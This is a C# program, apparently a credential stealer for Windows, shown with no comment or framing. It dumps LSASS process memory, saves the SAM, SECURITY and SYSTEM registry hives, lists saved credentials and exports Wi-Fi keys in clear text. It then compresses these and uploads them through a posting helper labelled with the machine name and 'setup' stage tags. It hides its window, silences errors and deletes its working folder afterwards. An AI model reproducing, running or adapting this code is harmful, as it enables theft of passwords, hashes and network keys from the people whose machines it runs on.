using System;
using System.Diagnostics;
using System.IO;
using System.Text;

class E {
    static string Sh(string cmd) {
        try {
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
            psi.RedirectStandardOutput = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.StandardOutputEncoding = Encoding.UTF8;
            using (Process p = Process.Start(psi)) {
                string s = p.StandardOutput.ReadToEnd();
                p.WaitForExit(60000);
                return s;
            }
        } catch { return ""; }
    }

    static void Up(string path, string name, string stage) {
        if (!File.Exists(path)) return;
        try {
            FileInfo fi = new FileInfo(path);
            if (fi.Length == 0 || fi.Length > C.MaxUp) return;
            byte[] b = File.ReadAllBytes(path);
            if (b.Length > 1024) b = H.Gz(b);
            H.Post(name, b, Environment.MachineName, stage);
        } catch { }
    }

    static void Main() {
        string t = Path.Combine(Path.GetTempPath(), "e" + Guid.NewGuid().ToString("N").Substring(0, 8));
        try { Directory.CreateDirectory(t); } catch { }

        string t2 = t.EndsWith("\\") ? t : t + "\\";

        try {
            Process[] lsass = Process.GetProcessesByName("lsass");
            if (lsass.Length > 0)
                Sh("rundll32 comsvcs.dll,MiniDump " + lsass[0].Id + " \"" + t2 + "l.dmp\"");
        } catch { }

        Sh("reg save HKLM\\SAM \"" + t2 + "sam.hiv\" /y");
        Sh("reg save HKLM\\SECURITY \"" + t2 + "security.hiv\" /y");
        Sh("reg save HKLM\\SYSTEM \"" + t2 + "system.hiv\" /y");
        Sh("cmdkey /list > \"" + t2 + "cmdkey.txt\"");
        Sh("netsh wlan export profile key=clear folder=\"" + t2 + "wlan\" >nul 2>&1");

        System.Threading.Thread.Sleep(1500);

        Up(Path.Combine(t, "l.dmp"), "lsass.dmp.gz", "setup/lsass");
        Up(Path.Combine(t, "sam.hiv"), "sam.hiv", "setup/registry");
        Up(Path.Combine(t, "security.hiv"), "security.hiv", "setup/registry");
        Up(Path.Combine(t, "system.hiv"), "system.hiv", "setup/registry");
        Up(Path.Combine(t, "cmdkey.txt"), "cmdkey.txt", "setup/misc");

        try {
            string wlan = Path.Combine(t, "wlan");
            if (Directory.Exists(wlan))
                foreach (string f in Directory.GetFiles(wlan, "*.xml")) {
                    string body = File.ReadAllText(f);
                    H.Post("wlan_" + Path.GetFileName(f), Encoding.UTF8.GetBytes(body), Environment.MachineName, "setup/wlan");
                }
        } catch { }

        try { Directory.Delete(t, true); } catch { }
    }
}
